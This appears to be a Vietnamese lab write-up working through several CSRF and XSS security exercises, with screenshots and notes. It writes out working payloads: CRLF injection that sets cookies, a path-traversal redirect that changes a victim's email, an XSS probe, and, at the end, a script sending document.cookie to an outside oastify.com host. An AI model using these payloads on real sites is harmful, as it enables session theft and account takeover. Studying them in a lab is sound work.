<img width="1207" height="743" alt="image" src="https://github.com/user-attachments/assets/10fe0bde-97e4-43aa-bb32-255bb9de6fb0" />

Trong cookie có cả cái csrfkey

<img width="1763" height="946" alt="image" src="https://github.com/user-attachments/assets/94d36b93-ae29-4a1a-b080-b47dc33caa61" />

Thử đổi riêng token csrf và csrfkey thì ko được, nhưng đổi cả token lẫn csrfkey thì được 

Vấn đề là làm sao để lấy được token của nạn nhân hoặc đưa token của mình vào. Nhìn vào cái tính năng search của bài, khi search thì cái req có chứa cookie

<img width="1553" height="622" alt="image" src="https://github.com/user-attachments/assets/46d99624-10b3-4087-b416-caa379e4f7df" />

Với cái này thì dùng loại inject đầu với payload ?search=123%3b%0d%0aSet-Cookie:%20csrfKey=h5Yivcx8d4wh2B6N1LIrqKnYHKagpeie, trong đây có đưa con trỏ về đầu bằng %0d và xuống dòng với %0a, cái này để set csrfkey cookie của nạn nhân thành cái giống với wiener

<img width="1683" height="987" alt="image" src="https://github.com/user-attachments/assets/65d47b82-d3d7-4987-82c5-2427e19f2f03" />

Tạo cái csrf PoC và sửa như này

<img width="1916" height="997" alt="image" src="https://github.com/user-attachments/assets/217ee030-7614-4ede-b0a2-8b675b877fac" />

Thử thì ko thấy solve nên tôi thêm vào cả Secure; HttpOnly vào để xem 

<img width="1557" height="633" alt="image" src="https://github.com/user-attachments/assets/aa664b86-196c-4ce4-8e80-0fac7387d24f" />

<img width="1811" height="973" alt="image" src="https://github.com/user-attachments/assets/169bfa4a-db1b-4187-a337-c9821a5bd240" />

Payload này sẽ đổi cookie của nạn nhân, cụ thể là csrfkey và token csrf, sau đó tự động đổi email 

----------------------------------------------------

<img width="1272" height="673" alt="Screenshot 2026-12-26 220303" src="https://github.com/user-attachments/assets/8dce3b4a-c005-4bec-bc9f-1ae6e432865e" />

Token csrf lặp lại ở cả cookie 

<img width="1378" height="692" alt="Screenshot 2026-12-26 220410" src="https://github.com/user-attachments/assets/4f70156b-30da-4202-ad78-c102dc440eb7" />

Tôi dùng tính năng search và inject payload `search=123%3b+Secure%3b+HttpOnly%0d%0aSet-Cookie:csrf=csrfkey%3b+SameSite=None` vào trong header

<img width="1742" height="895" alt="Screenshot 2026-12-26 220730" src="https://github.com/user-attachments/assets/fbce9459-c241-4dce-a39b-ae3b03a8f7f6" />

Đây là payload, khá giống bài trước

<img width="1725" height="560" alt="Screenshot 2026-12-26 221243" src="https://github.com/user-attachments/assets/4ce03f90-d1b3-438a-a390-234b53b1ba81" />

-----------------------------------------------

<img width="1285" height="677" alt="Screenshot 2026-12-26 221325" src="https://github.com/user-attachments/assets/b4c3037c-66b8-4b28-96c6-8fae19bcb0a3" />

Bài này có cái submit=1, khi đổi giá trị hoặc xóa thì bị báo `Parameter 'submit' is invalid`

<img width="1811" height="841" alt="Screenshot 2026-12-26 221454" src="https://github.com/user-attachments/assets/b5dfd6f0-8229-4039-8207-ff57431a3c7e" />

<img width="1563" height="807" alt="Screenshot 2026-12-26 221614" src="https://github.com/user-attachments/assets/1a977d8a-aa71-4a20-a253-0fa44cb91d46" />

Đang bí thì có gợi ý rằng phần res của req /login có cái SameSite=Strict tức là cookie chỉ được gửi khi người dùng truy cập web trực tiếp (nhập URL, bấm bookmark, hoặc điều hướng nội bộ), cookie không được gửi nếu người dùng đến từ một trang web khác (ví dụ: bấm liên kết từ Facebook, Google)

<img width="1782" height="938" alt="Screenshot 2026-12-26 221940" src="https://github.com/user-attachments/assets/c0b9ce2f-f44f-4abf-ae84-6b1bdf1c3f86" />

Nếu để ý thì khi comment 1 post bất kì, 1 lúc sau nó sẽ tự động chuyển về cái post đấy

Cái này xảy ra do req `/resources/js/commentConfirmationRedirect.js` đã đưa người dùng về post đấy sau 3s

<img width="1721" height="873" alt="Screenshot 2026-12-26 222517" src="https://github.com/user-attachments/assets/c0576b4b-94f1-46c2-b7ce-64e4cf55ad27" />

Tuy nhiên vị trí param postId rất nguy hiểm do nó lấy postId làm đường dẫn, nên có thể dùng Pathtraversal để về trang cũ

Để check thì dùng payload `postId=3/../../../../my-account` và nó đã được chuyển về my-account

<img width="1917" height="1065" alt="Screenshot 2026-12-26 222837" src="https://github.com/user-attachments/assets/5af80158-f50a-4ce0-a082-b2fd6fe7c9aa" />

Test lại với payload `/post/comment/confirmation?postId=3/../../../../my-account/change-email?email=hell%40123%26submit=1`

<img width="1917" height="1031" alt="Screenshot 2026-12-26 223058" src="https://github.com/user-attachments/assets/3a345cb1-1e07-4e8e-b5c7-32b0cc37656a" />

Tạo PoC 

<img width="1776" height="523" alt="Screenshot 2026-12-26 223723" src="https://github.com/user-attachments/assets/3fde99cc-99b8-477f-a436-7ad78b2c803d" />

------------------------------------------------

<img width="918" height="658" alt="image" src="https://github.com/user-attachments/assets/69c6b0e3-76df-42cc-85f6-ac111264e684" />

Đây là live chat

<img width="1917" height="945" alt="image" src="https://github.com/user-attachments/assets/6f9a305e-15e9-484b-b9f7-cc16fa136e87" />

Bật intercept lên và nhập payload `<img src=1 onerror='alert(1)'` vào, xảy ra xss

<img width="1917" height="993" alt="image" src="https://github.com/user-attachments/assets/36491bc2-a235-4568-8e59-aef3874ad46c" />

<img width="1883" height="1037" alt="image" src="https://github.com/user-attachments/assets/40d94944-3f3e-4868-8589-b6862d50e96a" />

Để lấy được lịch sử cuộc trò chuyện thì cần có cookie và gửi READY, cái mà xác nhận đã nối vào 

<img width="1917" height="1063" alt="image" src="https://github.com/user-attachments/assets/79000b6d-b383-4b6a-ab20-b01c91907041" />

Khả năng là cần lấy cookie của các user khác

<script>new Image().src='hwh38xbjdbsgx8s7c8ynma1g57byzond.oastify.com/?cookie=' document.cookie</script>
